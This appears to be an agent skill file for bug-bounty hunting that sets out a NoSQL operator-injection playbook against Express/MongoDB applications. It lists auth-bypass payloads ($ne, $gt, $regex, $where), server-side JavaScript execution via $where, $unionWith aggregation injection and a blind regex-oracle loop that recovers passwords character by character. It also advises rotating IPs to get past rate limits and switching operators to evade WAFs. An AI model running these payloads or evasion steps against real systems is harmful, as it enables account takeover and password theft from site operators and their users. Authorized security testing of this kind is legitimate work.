---
name: hunt-nosqli
description: Dedicated NoSQL operator injection hunting — MongoDB/CouchDB/Express operator abuse ($ne/$gt/$regex/$where/$unionWith), Mongoose $where bypass (CVE-2024-53900), Rocket.Chat $regex leak (CVE-2021-22911), auth bypass via {"$gt":""}, blind exfil via regex prefix oracle, server-side JS via $where. Use when target runs Express/MEAN/MERN, login uses JSON body, or API accepts Mongo-style query objects.
sources: hackerone_public, github_security_advisories, snyk_research, portswigger_research
report_count: 14
---

## When This Applies

- Login/body is JSON: `{"username":"...","password":"..."}`
- Query params map to DB filters: `?user[$gt]=`, `?filter={"$ne":...}`
- Stack hint Express/Mongoose/MongoDB (`X-Powered-By: Express`, Mongoose error strings)
- Auth compares user-supplied object directly against stored document

## Detection Battery (in order)

1. **Operator pass-through:** `{"username":{"$ne":null},"password":{"$ne":null}}`
   → login without valid creds = auth bypass SOLID.
2. **Empty-string gt:** `{"username":"admin","password":{"$gt":""}}` → any-password login.
3. **Regex oracle:** `{"username":"admin","password":{"$regex":"^a"}}` → iterate prefix,
   response difference (200 vs 401, len delta) = blind leak channel.
4. **$where JS:** `{"$where":"this.password.match(/^a/)"}` or
   `{"username":"admin","$where":"sleep(100)"}` (timing) → server-side JS exec.
5. **Aggregation inject:** `[{"$unionWith":"secret_collection"}]` in pipeline param.
6. **Mongoose bypass (CVE-2024-53900):** `$where` inside nested object where
   driver ≥ fix expected flat string — confirm version via error leak.

## Blind Exfil Engine

```
charset = a-z0-9 + specials observed in error strings
known = ""
loop:
  for c in charset:
    POST {"username":"admin","password":{"$regex":"^"+known+c}}
    if resp == SUCCESS (len/status differential): known += c; break
rate: 1-2 rps + jitter; stop on 3 full rounds no-hit (charset wrong, not vuln)
```

PoC = logged-in session cookie for unknown password, or full password string
recovered char-by-char with request log.

## Auth Bypass Payload Table

| Payload | Effect |
|---|---|
| `{"$ne":null}` both fields | match any doc |
| `{"$gt":""}` on password | string > empty always true |
| `{"$regex":".*"}` | match-all |
| `{"$exists":true}` | field presence only |
| `{"$where":"return true"}` | JS true |

## False-Positive Guards

- 200 on `$ne` but body = generic error page → NOT bypass; need session/token/set-cookie diff.
- Rate-limit 429 during regex loop → backoff 60s, rotate IP, resume at `known`.
- WAF blocks `$where` → try `$regex` path (usually unblocked, looks like search).

## Evidence Standard

SOLID = session cookie/token issued for wrong password + replay works in fresh
session. PLAUSIBLE = consistent boolean differential but no session issued.
Report: request/response pair, differential bytes, recovered prefix log.
